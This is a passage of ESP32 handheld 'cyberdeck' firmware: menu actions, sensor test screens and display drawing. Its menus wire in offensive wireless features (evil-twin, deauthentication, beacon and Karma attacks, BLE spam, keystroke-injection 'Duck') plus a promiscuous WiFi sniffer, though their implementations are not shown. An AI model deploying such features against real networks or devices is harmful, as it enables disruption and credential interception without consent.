  if (!ir_manual_begin()) { show_msg("IR", "IR start failed\n(RMT busy?)."); return; }
  g_ir_mode = 1;
  g_ir_find_cur = 0;
  g_ir_find_last = -1;
  g_view = VIEW_IR;
}
static void act_ir_mytv() {
  int idx = ir_mytv_load();
  if (idx < 0 || idx >= ir_count()) {
    show_msg("My TV", "No saved code yet.\nUse Find My TV\nto set one.");
    return;
  }
  if (!ir_manual_begin()) { show_msg("My TV", "IR busy."); return; }
  ir_manual_send(idx);
  ir_manual_end();
  snprintf(g_ir_msg, sizeof(g_ir_msg), "Sent your saved\ncode (#%d).", idx);
  show_msg("My TV", g_ir_msg);
}

// ---------- LocalServe actions ----------
// Wireless: reuse the WiFi scan/connect flow, then start the file server on the
// STA netif (handled in do_wifi_connect when g_serve_mode is set).
static bool ls_prepare_wifi() {
  if (!wifi_net_start()) return false;
  if (!g_aps) g_aps = (wifi_ap_t*)malloc(sizeof(wifi_ap_t) * WIFI_MAX_AP);
  if (!g_aps) { wifi_net_stop(); return false; }
  return true;
}
static void act_ls_wireless() {
  if (sniffer_running()) { show_msg("LOCALSERVE", "Leave LocalServe first\nto switch radio mode."); return; }
  if (!ls_prepare_wifi()) {
    show_msg("LOCALSERVE", "WiFi not ready.\nLeave and re-enter\nLocalServe.");
    return;
  }
  g_serve_mode = true;
  g_evil_mode  = false;
  g_view = VIEW_WIFISCAN;
  wifi_scan_now();
}
static void act_ls_remote() {
  if (sniffer_running()) { show_msg("REMOTE HID", "Leave LocalServe first\nto switch radio mode."); return; }
  if (!g_sd_ok) { show_msg("REMOTE HID", "No SD card.\nNeed /sites/remote/."); return; }
  if (!ls_prepare_wifi()) {
    show_msg("REMOTE HID", "WiFi not ready.\nLeave and re-enter\nLocalServe.");
    return;
  }
  g_serve_mode  = false;
  g_remote_mode = true;
  g_evil_mode   = false;
  g_view = VIEW_WIFISCAN;
  wifi_scan_now();
}
static void act_ls_wired() {
  if (!g_sd_ok) {
    show_msg("LOCALSERVE", "No SD card.\nNeed /sdcard/sites.");
    return;
  }
  uhid_stop();                 // Wired needs the USB-OTG PHY that USB-HID holds.
  if (!usb_net_start()) {
    show_msg("USB-NET FAIL", usb_net_last_err());
    return;
  }
  bool up = ls_http_start();
  char ip[20]; usb_net_ip(ip, sizeof(ip));
  snprintf(g_wifi_stat, sizeof(g_wifi_stat),
    up ? "Serving /sites at\nhttp://%s/\n\nPlug USB into a PC;\na wired adapter\nappears."
       : "Server start FAILED.\nCard not mounted?\n(%s)", ip);
  show_msg("LOCALSERVE", g_wifi_stat);
}
// Sniffer: USB-NCM up + promiscuous WiFi capture, served as live JSON. The
// radio hops channels while USB carries HTTP (separate hardware, they coexist).
// Captured data stays in RAM; only the viewer page lives on SD (/sites/sniff/).
static void act_ls_sniffer() {
  if (!g_sd_ok) { show_msg("SNIFFER", "No SD card.\nNeed /sites/sniff/."); return; }
  if (!wifi_net_start()) { show_msg("SNIFFER", "WiFi not ready."); return; }
  uhid_stop();
  if (!usb_net_start()) { show_msg("USB-NET FAIL", usb_net_last_err()); return; }
  if (!ls_http_start()) { show_msg("SNIFFER", "Server start failed."); return; }
  if (!sniffer_start()) { show_msg("SNIFFER", "Promiscuous start\nfailed."); return; }
  g_view = VIEW_SNIFF;
}

// Gateway: share the WiFi uplink to a PC over the USB-NCM adapter. Join WiFi
// (STA) via the usual scan/connect flow (g_gateway_mode routes do_wifi_connect
// to bring up NCM + NAPT once associated), so the host plugged into USB gets
// real internet through 192.168.7.1.
static void act_ls_gateway() {
  if (sniffer_running()) { show_msg("GATEWAY", "Leave LocalServe first\nto switch radio mode."); return; }
  if (!ls_prepare_wifi()) { show_msg("GATEWAY", "WiFi not ready.\nLeave and re-enter\nLocalServe."); return; }
  g_serve_mode   = false;
  g_gateway_mode = true;
  g_evil_mode    = false;
  g_view = VIEW_WIFISCAN;
  wifi_scan_now();
}

// ---------- Servo test (SG90 on Grove G1 / GPIO1, LEDC PWM) ----------
// Dev/hardware bringup screen. Drives one hobby servo off the Grove port: 50 Hz
// pulse, 0.5-2.5 ms mapped to 0-180 deg. Power the servo from a SEPARATE 5V
// supply (shared GND); the Grove 5V rail browns the board out under stall.
#define SERVO_GPIO     GPIO_NUM_1
#define SERVO_TIMER    LEDC_TIMER_1
#define SERVO_CH       LEDC_CHANNEL_2
#define SERVO_RESBITS  LEDC_TIMER_14_BIT
#define SERVO_MAXDUTY  16384          // 2^14, full 20 ms period

#define SERVO_US_MIN   400          // clamp: safe pulse floor
#define SERVO_US_MAX   2600         // clamp: safe pulse ceiling

static bool  g_servo_attached = false;
static int   g_servo_screen   = 0;    // 0 calibrate (us), 1 roll (sweep)
// --- calibrate screen ---
static int   g_servo_us       = 1500; // live pulse width in microseconds
static const int g_servo_steps[] = { 1, 5, 10, 50, 100 };
static int   g_servo_stepi    = 2;    // index into g_servo_steps (default 10us)
// --- roll screen ---
static int   g_servo_roll     = 0;    // 0 sweep, 1 wiggle, 2 ends-snap
static int   g_servo_speed    = 4;    // deg advanced per ~16 ms tick (1..12)
static float g_servo_angle    = 90.0f;
static int   g_servo_dir      = 1;
static bool  g_servo_run      = false;
static int   g_servo_dwell    = 0;    // ends-snap hold, in ticks

static const char* servo_roll_name(int r) {
  switch (r) { case 0: return "Sweep 0-180"; case 1: return "Wiggle 60-120"; default: return "Ends snap"; }
}

// Emit a raw pulse width in microseconds (the primary calibration primitive).
static void servo_write_us(int us) {
  if (us < SERVO_US_MIN) us = SERVO_US_MIN;
  if (us > SERVO_US_MAX) us = SERVO_US_MAX;
  uint32_t duty = (uint32_t)((float)us * SERVO_MAXDUTY / 20000.0f + 0.5f);
  ledc_set_duty(LEDC_LOW_SPEED_MODE, SERVO_CH, duty);
  ledc_update_duty(LEDC_LOW_SPEED_MODE, SERVO_CH);
}

static void servo_write_angle(float a) {
  if (a < 0) a = 0;
  if (a > 180) a = 180;
  servo_write_us((int)(500.0f + (a / 180.0f) * 2000.0f + 0.5f));  // 0.5..2.5 ms
}

static bool servo_attach() {
  if (g_servo_attached) return true;
  ledc_timer_config_t t = {};
  t.speed_mode      = LEDC_LOW_SPEED_MODE;
  t.duty_resolution = SERVO_RESBITS;
  t.timer_num       = SERVO_TIMER;
  t.freq_hz         = 50;
  t.clk_cfg         = LEDC_AUTO_CLK;
  if (ledc_timer_config(&t) != ESP_OK) return false;
  ledc_channel_config_t c = {};
  c.gpio_num   = SERVO_GPIO;
  c.speed_mode = LEDC_LOW_SPEED_MODE;
  c.channel    = SERVO_CH;
  c.timer_sel  = SERVO_TIMER;
  c.duty       = 0;
  c.hpoint     = 0;
  if (ledc_channel_config(&c) != ESP_OK) return false;
  g_servo_attached = true;
  return true;
}

static void servo_detach() {
  if (!g_servo_attached) return;
  ledc_stop(LEDC_LOW_SPEED_MODE, SERVO_CH, 0);   // pin low = no pulse = servo relaxes
  g_servo_attached = false;
}

static void act_servo_cal() {
  if (!servo_attach()) { show_msg("Servo", "LEDC init failed.\nIs G1 (GPIO1)\nin use?"); return; }
  g_servo_screen = 0;
  g_servo_run    = false;
  servo_write_us(g_servo_us);
  g_view = VIEW_SERVO;
}

static void act_servo_roll() {
  if (!servo_attach()) { show_msg("Servo", "LEDC init failed.\nIs G1 (GPIO1)\nin use?"); return; }
  g_servo_screen = 1;
  g_servo_run    = false;
  g_servo_angle  = 90.0f;
  g_servo_dir    = 1;
  g_servo_dwell  = 0;
  servo_write_angle(g_servo_angle);
  g_view = VIEW_SERVO;
}

// ---------- Grove mini-OLED (SSD1306 on G1/G2) ----------
// Lazy: oled_begin() on enter, oled_end() on exit. Shares the Grove port with
// Servo (both want GPIO1), so only one is plugged in at a time; both are
// mutually exclusive tools, so entering one leaves the other torn down.
static int      g_oled_screen = 0;    // 0 banner, 1 uptime, 2 shapes
static uint32_t g_oled_t0     = 0;    // ms at entry (for the uptime demo)

static void act_oled() {
  if (!oled_begin()) {
    show_msg("OLED", "No I2C screen on\nGrove G1/G2.\nSCL=G1 SDA=G2\n+ 3V3 and GND.");
    return;
  }
  g_oled_screen = 0;
  g_oled_t0 = pdTICKS_TO_MS(xTaskGetTickCount());
  g_view = VIEW_OLED;
}

// ---------- Grove VL53L0X ToF (0x29 on G1/G2) ----------
// Lazy: tof_begin() on enter, tof_end() on exit. Shares the Grove port with
// Servo and OLED (one plugged in at a time). Live single-shot distance + a
// WALL / FLOOR / CLIFF zone readout (the tiny-bot 3-zone cliff/wall trick).
static uint16_t g_tof_mm    = 0;      // last reading
static bool     g_tof_valid = false;
static uint16_t g_tof_min   = 0xFFFF; // observed min/max (valid readings)
static uint16_t g_tof_max   = 0;
static int      g_tof_near  = 80;     // <= near  -> WALL (mm)
static int      g_tof_far   = 400;    // >= far   -> CLIFF (mm)
static int      g_tof_edit  = 0;      // 0 edit near, 1 edit far

static void act_tof() {
  if (!tof_begin()) {
    show_msg("ToF", "No VL53L0X on\nGrove G1/G2.\nSCL=G1 SDA=G2\n+ 3V3 and GND.");
    return;
  }
  g_tof_min = 0xFFFF; g_tof_max = 0; g_tof_valid = false; g_tof_edit = 0;
  g_view = VIEW_TOF;
}

// ---------- Grove MPU6050 IMU (0x68 on G1/G2) ----------
// Lazy: mpu_begin() on enter, mpu_end() on exit (sensor put to sleep). Shares
// the Grove port with Servo/OLED/ToF (one at a time). Live accel/gyro plus a
// pitch/roll + STILL/MOVING readout (the tiny-bot pickup/tilt preview).
static mpu_sample_t g_mpu;
static int          g_mpu_screen = 0;    // 0 raw accel/gyro, 1 tilt/motion

static char g_mpu_msg[96];
static void act_mpu() {
  if (!mpu_begin()) {
    char found[48];
    mpu_scan(found, sizeof(found));
    snprintf(g_mpu_msg, sizeof(g_mpu_msg),
             "No MPU. err:%s\nI2C scan G1/G2:\n%s", mpu_err(), found);
    show_msg("IMU", g_mpu_msg);
    return;
  }
  g_mpu_screen = 0;
  g_view = VIEW_MPU;
}

// ---------- TinyBot remote (ESP-NOW link to the XIAO C3 bot) ----------
// Two screens share VIEW_TBOT: g_tbot_screen 0 = drive (tank wasd), 1 = trim
// (per-wheel neutral us, saved to the bot's flash over the air).
static int g_tbot_screen = 0;
static int g_tbot_wheel  = 0;                         // trim: selected 0..3
static int g_tbot_us[4]  = { 1500, 1500, 1500, 1500 };
static int g_tbot_speed  = 60;                        // drive magnitude 10..100
static uint32_t g_tbot_saved_at = 0;                  // ms of last SAVE (flash)
static int      g_tbot_dir      = 0;                  // 0 stop 1 fwd 2 back 3 left 4 right
static uint32_t g_tbot_tx_at    = 0;                  // ms of last drive tx (keepalive)
static const char* TBOT_WN[4] = { "FL", "FR", "RL", "RR" };

static void act_tbot() {
  if (!tbot_link_begin()) {
    show_msg("TinyBot", "ESP-NOW init failed.\nAnother radio mode\nmay be running.");
    return;
  }
  g_tbot_screen = 0;
  g_view = VIEW_TBOT;
  g_ui_dirty = true;
}

// ---------- Menu tree ----------
static MenuItem control_items[] = {
  { "Keyboard", KIND_ACTION, 0, act_ble_kb, 0, 0 },
  { "Mouse",    KIND_ACTION, 0, act_ble_ms, 0, 0 },
  { "Gamepad",  KIND_ACTION, 0, act_ble_gp, 0, 0 },
  { "Reader",   KIND_ACTION, 0, act_ble_reader, 0, 0 },
};
static Menu control_menu = { "CONTROL", control_items, 4, 0, 0 };

static MenuItem ble_items[] = {
  { "Control",      KIND_SUBMENU, &control_menu, 0, 0, 0 },
  { "Duck",         KIND_ACTION,  0, act_ble_duck, 0, 0 },
  { "BLE Spam",     KIND_ACTION,  0, act_blespam, 0, 0 },
  { "Forget Bonds", KIND_ACTION,  0, act_forget, 0, 0 },
  { "Info",         KIND_ACTION,  0, act_info,   0, 0 },
};
static Menu ble_menu = { "BLE", ble_items, 5, 0, 0 };

static void act_forget_wifi() {
  wifi_cred_forget_all();
  show_msg("WIFI", "Saved WiFi networks\ncleared. You will be\nasked for passwords\nagain.");
}
static MenuItem set_items[] = {
  { "Logging",   KIND_TOGGLE, 0, 0, &g_log_on,  on_log_toggle },
  { "Animation", KIND_TOGGLE, 0, 0, &g_anim_on, on_anim_toggle },
  { "Temp Bar",  KIND_TOGGLE, 0, 0, &g_temp_on, on_temp_toggle },
  { "Temp Rate", KIND_CYCLE,  0, act_temp_rate, 0, 0, &g_temp_sec },
  { "Temp Debug",KIND_ACTION, 0, act_temp_debug, 0, 0 },
  { "Memory",    KIND_ACTION, 0, act_memory_info, 0, 0 },
  { "Power Save",KIND_TOGGLE, 0, 0, &g_power_save, on_power_toggle },
  { "Screen Off",KIND_CYCLE,  0, act_screen_off, 0, 0, &g_blank_sec },
  { "Forget WiFi",KIND_ACTION, 0, act_forget_wifi, 0, 0 },
  { "About",     KIND_ACTION, 0, act_about, 0, 0 },
};
static Menu set_menu = { "SETTINGS", set_items, 10, 0, 0 };

// USB mirrors BLE: USB > Control > Keyboard / Mouse / Gamepad (native USB HID).
static MenuItem usb_control_items[] = {
  { "Keyboard", KIND_ACTION, 0, act_usb_kb, 0, 0 },
  { "Mouse",    KIND_ACTION, 0, act_usb_ms, 0, 0 },
  { "Gamepad",  KIND_ACTION, 0, act_usb_gp, 0, 0 },
  { "Reader",   KIND_ACTION, 0, act_usb_reader, 0, 0 },
};
static Menu usb_control_menu = { "USB CONTROL", usb_control_items, 4, 0, 0 };

static MenuItem usb_items[] = {
  { "Control", KIND_SUBMENU, &usb_control_menu, 0, 0, 0 },
  { "Duck",    KIND_ACTION,  0, act_usb_duck, 0, 0 },
};
static Menu usb_menu = { "USB", usb_items, 2, 0, 0 };

// Storage: microSD browser (lazy-mount on entry, auto-unmount on leaving).
static MenuItem storage_items[] = {
  { "Browse",    KIND_ACTION, 0, act_browse,    0, 0 },
  { "Card Info", KIND_ACTION, 0, act_card_info, 0, 0 },
  { "Refresh",   KIND_ACTION, 0, act_refresh,   0, 0 },
};
static Menu storage_menu = { "STORAGE", storage_items, 3, 0, 0 };

// WiFi: scan / connect+test / hotspot (lazy stack; exclusive with BLE+USB).
static MenuItem wifi_items[] = {
  { "Scan",      KIND_ACTION, 0, act_wifi_scan, 0, 0 },
  { "Hotspot",   KIND_ACTION, 0, act_hotspot,   0, 0 },
  { "Evil-Twin", KIND_ACTION, 0, act_eviltwin,  0, 0 },
  { "Deauth",    KIND_ACTION, 0, act_deauth,    0, 0 },
  { "Beacon",    KIND_ACTION, 0, act_beacon,    0, 0 },
  { "Karma",     KIND_ACTION, 0, act_karma,     0, 0 },
  { "Free Heap", KIND_ACTION, 0, act_wifi_heap, 0, 0 },
};
static Menu wifi_menu = { "WIFI", wifi_items, 7, 0, 0 };

// LocalServe: host a static multi-site tree off the microSD over the network.
// Wireless = join WiFi (STA); Wired = USB-NCM without starting WiFi.
static MenuItem ls_items[] = {
  { "Wireless (WiFi)", KIND_ACTION, 0, act_ls_wireless, 0, 0 },
  { "Wired (USB-NCM)", KIND_ACTION, 0, act_ls_wired,    0, 0 },
  { "Sniffer (NCM)",   KIND_ACTION, 0, act_ls_sniffer,  0, 0 },
  { "Gateway USB->WiFi", KIND_ACTION, 0, act_ls_gateway, 0, 0 },
  { "Remote (HID)",    KIND_ACTION, 0, act_ls_remote,  0, 0 },
};
static Menu localserve_menu = { "LOCALSERVE", ls_items, 5, 0, 0 };

// IR: front emitter (GPIO44) via RMT. Self-contained, no radio.
static MenuItem ir_items[] = {
  { "Blast All Off", KIND_ACTION, 0, act_ir_blast, 0, 0 },
  { "Find My TV",    KIND_ACTION, 0, act_ir_find,  0, 0 },
  { "My TV",         KIND_ACTION, 0, act_ir_mytv,  0, 0 },
};
static Menu ir_menu = { "IR", ir_items, 3, 0, 0 };

// Servo: dev/hardware test on Grove G1 (GPIO1). Calibrate = raw us pulse (find
// the continuous-servo dead-stop midpoint); Roll = auto sweep demo.
static MenuItem servo_items[] = {
  { "Calibrate (us)", KIND_ACTION, 0, act_servo_cal,  0, 0 },
  { "Roll / Sweep",   KIND_ACTION, 0, act_servo_roll, 0, 0 },
};
static Menu servo_menu = { "SERVO", servo_items, 2, 0, 0 };

static MenuItem root_items[] = {
  { "BLE",      KIND_SUBMENU, &ble_menu,     0, 0, 0 },
  { "USB",      KIND_SUBMENU, &usb_menu,     0, 0, 0 },
  { "Storage",  KIND_SUBMENU, &storage_menu, 0, 0, 0 },
  { "WiFi",       KIND_SUBMENU, &wifi_menu,       0, 0, 0 },
  { "LocalServe", KIND_SUBMENU, &localserve_menu, 0, 0, 0 },
  { "IR",         KIND_SUBMENU, &ir_menu,         0, 0, 0 },
  { "Servo",      KIND_SUBMENU, &servo_menu,      0, 0, 0 },
  { "OLED",       KIND_ACTION,  0, act_oled,         0, 0 },
  { "ToF",        KIND_ACTION,  0, act_tof,          0, 0 },
  { "IMU",        KIND_ACTION,  0, act_mpu,          0, 0 },
  { "TinyBot",    KIND_ACTION,  0, act_tbot,         0, 0 },
  { "Settings",   KIND_SUBMENU, &set_menu,        0, 0, 0 },
};
static Menu root_menu = { "NEXUS", root_items, 12, 0, 0 };

// ---------- Layout ----------
static const int LMARGIN = 12;                // shift past a damaged left column
static const int W = 240 - LMARGIN, H = 135;  // usable width; sprite pushed at +LMARGIN
static const int BAR_H = 16;
static const int ROW_H = 22;
static const int LIST_Y = BAR_H + 4;
static const int VIS = (H - LIST_Y) / ROW_H;

// ---------- Top-bar icons ----------
// Bluetooth rune centered on cx, vertical span t..b. `on` = bright.
static void icon_bt(int cx, int t, int b, bool on) {
  uint16_t col = on ? C_ACCENT : C_DIM;
  int m = (t + b) / 2;
  int q1 = t + (b - t) / 4;
  int q3 = b - (b - t) / 4;
  int dx = 3;
  canvas.drawLine(cx, t, cx, b, col);
  canvas.drawLine(cx, t, cx + dx, q1, col);
  canvas.drawLine(cx + dx, q1, cx - dx, q3, col);
  canvas.drawLine(cx, b, cx + dx, q3, col);
  canvas.drawLine(cx + dx, q3, cx - dx, q1, col);
  (void)m;
}
// WiFi strength bars; right edge at rx, baseline y1. pct 0..100.
static void icon_wifi(int rx, int y1, int pct) {
  int bars = (pct <= 0) ? 0 : (pct < 34 ? 1 : (pct < 67 ? 2 : 3));
  for (int i = 0; i < 3; i++) {
    int bw = 2;
    int bh = 3 + i * 3;
    int bx = rx - (2 - i) * (bw + 1) - bw;
    uint16_t col = (i < bars) ? C_ACCENT : C_SELBG;
    canvas.fillRect(bx, y1 - bh, bw, bh, col);
  }
}

static void draw_statusbar(const char* title) {
  canvas.setFont(&fonts::Font2);
  canvas.setTextColor(C_TEXT, C_BG);
  canvas.setTextDatum(textdatum_t::top_left);
  canvas.drawString(title, 6, 1);

  int rx = W - 6;
  // battery %
  char pct[8];
  snprintf(pct, sizeof(pct), "%d%%", g_batt_pct);
  canvas.setTextDatum(textdatum_t::top_right);
  uint16_t bc = (g_batt_pct <= 15) ? C_RED : (g_batt_chg ? C_ACCENT : C_DIM);
  canvas.setTextColor(bc, C_BG);
  canvas.drawString(pct, rx, 1);
  int w = canvas.textWidth(pct);
  rx -= w;
  if (g_batt_chg) {
    int bx = rx - 7;
    canvas.fillTriangle(bx + 4, 2, bx, 8, bx + 4, 8, C_ACCENT);
    canvas.fillTriangle(bx + 2, 7, bx + 6, 7, bx + 2, 13, C_ACCENT);
    rx -= 9;
  }
  rx -= 8;
  // die temperature
  if (g_temp_on) {
    char ts[8];
    if (g_t_re == ESP_OK) snprintf(ts, sizeof(ts), "%dC", g_temp_c);
    else snprintf(ts, sizeof(ts), "--C");
    uint16_t tc = (g_temp_c >= 70) ? C_RED : (g_temp_c >= 50) ? C_AMBER : C_DIM;
    canvas.setFont(&fonts::Font2);
    canvas.setTextColor(tc, C_BG);
    canvas.setTextDatum(textdatum_t::top_right);
    canvas.drawString(ts, rx, 1);
    rx -= canvas.textWidth(ts);
    rx -= 8;
  }
  // Bluetooth
  if (g_ble_state > 0) {
    icon_bt(rx - 3, 2, 13, g_ble_state == 2);
    rx -= 9;
    rx -= 8;
  }
  // WiFi (hidden until in use)
  if (g_wifi_pct > 0) {
    icon_wifi(rx, 13, g_wifi_pct);
    rx -= 12;
  }
  // USB HID state (dim = waiting for host, accent = mounted)
  if (g_usb_state > 0) {
    canvas.setFont(&fonts::Font2);
    canvas.setTextColor(g_usb_state == 2 ? C_ACCENT : C_DIM, C_BG);
    canvas.setTextDatum(textdatum_t::top_right);
    canvas.drawString("USB", rx, 1);
    rx -= canvas.textWidth("USB") + 6;
  }
  canvas.drawFastHLine(0, BAR_H, W, C_SELBG);
}

// ---------- Menu rendering ----------
static void draw_menu(Menu* m, float accent_y) {
  canvas.fillSprite(C_BG);
  draw_statusbar(m->title);
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::middle_left);

  bool overflow = m->count > VIS;
  int listw = overflow ? W - 6 : W;

  for (int r = 0; r < VIS; r++) {
    int idx = m->top + r;
    if (idx >= m->count) break;
    MenuItem* it = &m->items[idx];
    int y = LIST_Y + r * ROW_H;
    bool selected = (idx == m->sel);
    if (selected) canvas.fillRect(0, y, listw, ROW_H, C_SELBG);

    char buf[48];
    if (it->kind == KIND_TOGGLE) {
      snprintf(buf, sizeof(buf), "%s: %s", it->label, (*it->flag) ? "ON" : "OFF");
    } else if (it->kind == KIND_CYCLE) {
      int cv = it->ival ? *it->ival : 0;
      if (cv == 0)        snprintf(buf, sizeof(buf), "%s: Off", it->label);
      else if (cv >= 120) snprintf(buf, sizeof(buf), "%s: %dm", it->label, cv / 60);
      else                snprintf(buf, sizeof(buf), "%s: %ds", it->label, cv);
    } else {
      snprintf(buf, sizeof(buf), "%s", it->label);
    }
    canvas.setTextColor(selected ? C_TEXT : C_DIM, selected ? C_SELBG : C_BG);
    canvas.drawString(buf, 16, y + ROW_H / 2);

    if (selected && (it->kind == KIND_SUBMENU || it->kind == KIND_ACTION)) {
      canvas.setTextColor(C_ACCENT, C_SELBG);
      canvas.setTextDatum(textdatum_t::middle_right);
      canvas.drawString(">", listw - 8, y + ROW_H / 2);
      canvas.setTextDatum(textdatum_t::middle_left);
    }
  }

  float rel = accent_y - m->top;
  if (rel >= 0 && rel < VIS) {
    int y = LIST_Y + (int)(rel * ROW_H);
    canvas.fillRect(0, y + 2, 3, ROW_H - 4, C_ACCENT);
  }

  if (overflow) {
    int trackh = VIS * ROW_H;
    int thumbh = trackh * VIS / m->count;
    if (thumbh < 8) thumbh = 8;
    int range = m->count - VIS;
    int thumby = LIST_Y + (range ? (m->top * (trackh - thumbh) / range) : 0);
    canvas.fillRect(W - 3, LIST_Y, 2, trackh, C_SELBG);
    canvas.fillRect(W - 3, thumby, 2, thumbh, C_ACCENT);
  }
  if (g_ble_state == 1) {
    canvas.setFont(&fonts::Font2);
    canvas.setTextColor(C_AMBER, C_BG);
    canvas.setTextDatum(textdatum_t::bottom_right);
    canvas.drawString("PIN " NEXUS_PIN, W - 6, H - 2);
  }
  canvas.pushSprite(LMARGIN, 0);
}

static void draw_msg() {
  canvas.fillSprite(C_BG);
  draw_statusbar(g_msg_title);
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  int y = LIST_Y + 2;
  const char* p = g_msg_body;
  char line[64];
  bool first = true;
  while (*p) {
    int i = 0;
    while (*p && *p != '\n' && i < 63) line[i++] = *p++;
    line[i] = 0;
    if (*p == '\n') p++;
    canvas.setTextColor(first ? C_ACCENT : C_TEXT, C_BG);
    canvas.drawString(line, 10, y);
    y += 20;
    first = false;
  }
  canvas.setTextColor(C_DIM, C_BG);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.drawString(", back", 10, H - 4);
  canvas.pushSprite(LMARGIN, 0);
}

// connection status chip (shared by HID screens)
static void draw_conn_chip() {
  bool c = hid_connected();
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  if (c) {
    canvas.setTextColor(C_ACCENT, C_BG);
    canvas.drawString("connected", 10, LIST_Y);
    return;
  }
  if (g_xport == XPORT_USB) {
    canvas.setTextColor(C_AMBER, C_BG);
    canvas.drawString("waiting for USB host", 10, LIST_Y);
  } else {
    canvas.setTextColor(C_AMBER, C_BG);
    canvas.drawString("advertising", 10, LIST_Y);
    canvas.setTextColor(C_DIM, C_BG);
    canvas.setTextDatum(textdatum_t::top_right);
    canvas.drawString("PIN " NEXUS_PIN, W - 10, LIST_Y);
  }
}

static void draw_kb_screen() {
  canvas.fillSprite(C_BG);
  char _t[24]; snprintf(_t, sizeof(_t), "%s KEYBOARD", xport_name());
  draw_statusbar(_t);
  draw_conn_chip();
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("type to send  (Aa = shift)", 10, LIST_Y + 22);
  // echo buffer
  canvas.setTextColor(C_TEXT, C_BG);
  canvas.drawString(g_kbbuf, 10, LIST_Y + 44);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.drawString("` exit", 10, H - 4);
  canvas.pushSprite(LMARGIN, 0);
}

static void mouse_pill(int x, int y, const char* s, bool on) {
  const int w = 30, hgt = 18;
  canvas.fillRoundRect(x, y, w, hgt, 4, on ? C_ACCENT : C_SELBG);
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::middle_center);
  canvas.setTextColor(on ? C_BG : C_DIM, on ? C_ACCENT : C_SELBG);
  canvas.drawString(s, x + w / 2, y + hgt / 2);
}
static void draw_mouse_screen() {
  canvas.fillSprite(C_BG);
  char _t[24]; snprintf(_t, sizeof(_t), "%s MOUSE", xport_name());
  draw_statusbar(_t);
  draw_conn_chip();
  canvas.setFont(&fonts::Font2);

  // movement + scroll hint
  canvas.setTextDatum(textdatum_t::top_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("move ;./,/   scroll k/j", 10, LIST_Y + 20);

  // speed readout
  char sb[16];
  snprintf(sb, sizeof(sb), "SPD %s", MOUSE_SPD_NAME[g_mouse_spd_i]);
  canvas.setTextDatum(textdatum_t::top_right);
  canvas.setTextColor(C_ACCENT, C_BG);
  canvas.drawString(sb, W - 10, LIST_Y + 20);

  // live button + scroll pills
  int py = LIST_Y + 44;
  mouse_pill(10,  py, "L",  g_mouse_btn_disp & 1);
  mouse_pill(46,  py, "R",  g_mouse_btn_disp & 2);
  mouse_pill(82,  py, "M",  g_mouse_btn_disp & 4);
  bool su = g_mouse_whl_disp > 0, sd = g_mouse_whl_disp < 0;
  mouse_pill(132, py, su ? "UP" : (sd ? "DN" : "WH"), su || sd);

  // key legend
  canvas.setFont(&fonts::Font2);
  canvas.setTextDatum(textdatum_t::top_left);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.drawString("L=spc R=m M=n  s=speed", 10, py + 24);

  canvas.setTextColor(C_DIM, C_BG);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.drawString("` exit", 10, H - 4);
  canvas.pushSprite(LMARGIN, 0);
}

static void draw_pad_screen() {
  canvas.fillSprite(C_BG);
  char _t[24]; snprintf(_t, sizeof(_t), "%s GAMEPAD", xport_name());
  draw_statusbar(_t);
  draw_conn_chip();
  // button pads
  const char* labels[8] = { "A", "B", "X", "Y", "L", "R", "St", "Se" };
  for (int i = 0; i < 8; i++) {
    int col = i % 4;
    int row = i / 4;
    int bx = 12 + col * 40;
    int by = LIST_Y + 24 + row * 30;
    bool on = (g_pad_btns >> i) & 1;
    canvas.fillRoundRect(bx, by, 32, 24, 4, on ? C_ACCENT : C_SELBG);
    canvas.setTextColor(on ? C_BG : C_DIM, on ? C_ACCENT : C_SELBG);
    canvas.setTextDatum(textdatum_t::middle_center);
    canvas.setFont(&fonts::Font2);
    canvas.drawString(labels[i], bx + 16, by + 12);
  }
  // dpad direction readout
  canvas.setTextDatum(textdatum_t::top_right);
  canvas.setTextColor(C_DIM, C_BG);
  char d[16];
  snprintf(d, sizeof(d), "x%+d y%+d", g_pad_x / 127, g_pad_y / 127);
  canvas.drawString(d, W - 8, LIST_Y);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.setTextDatum(textdatum_t::bottom_left);
  canvas.drawString("` exit  ;./,/ dpad  asdf/qw btns", 10, H - 4);
  canvas.pushSprite(LMARGIN, 0);
}

// ---------- Boot splash ----------
static void boot_splash() {
  canvas.setFont(&fonts::Font4);
  canvas.setTextDatum(textdatum_t::middle_center);
  const char* word = "NEXUS";
  canvas.fillSprite(C_BG);
  int tw = canvas.textWidth(word);
  for (int step = 0; step <= W; step += 16) {
    canvas.fillSprite(C_BG);
    canvas.setTextColor(C_TEXT, C_BG);
    canvas.drawString(word, W / 2, H / 2);
    if (step < W) canvas.fillRect(step, 0, W - step, H, C_BG);
    if (step < W) canvas.drawFastVLine(step, 0, H, C_ACCENT);
    canvas.pushSprite(LMARGIN, 0);
    vTaskDelay(pdMS_TO_TICKS(16));
  }
  canvas.fillSprite(C_BG);
  canvas.setTextColor(C_TEXT, C_BG);
  canvas.drawString(word, W / 2, H / 2);
  canvas.fillRect(W / 2 - tw / 2, H / 2 + 16, tw, 2, C_ACCENT);
  canvas.setFont(&fonts::Font2);
  canvas.setTextColor(C_DIM, C_BG);
  canvas.setTextDatum(textdatum_t::middle_center);
  canvas.drawString("cyberdeck // stage 2", W / 2, H / 2 + 30);
  canvas.pushSprite(LMARGIN, 0);
  vTaskDelay(pdMS_TO_TICKS(600));
}

// ---------- Menu navigation ----------
static void move_sel(Menu* m, int delta) {
  int old = m->sel;
  int ns = m->sel + delta;
  if (ns < 0) ns = m->count - 1;
  if (ns >= m->count) ns = 0;
  m->sel = ns;
  if (m->sel < m->top) m->top = m->sel;
  if (m->sel >= m->top + VIS) m->top = m->sel - VIS + 1;
  if (g_anim_on && old != m->sel) {
    g_anim_menu = m;
    g_anim_from = (float)old;
    g_anim_start = xTaskGetTickCount();
  }
}

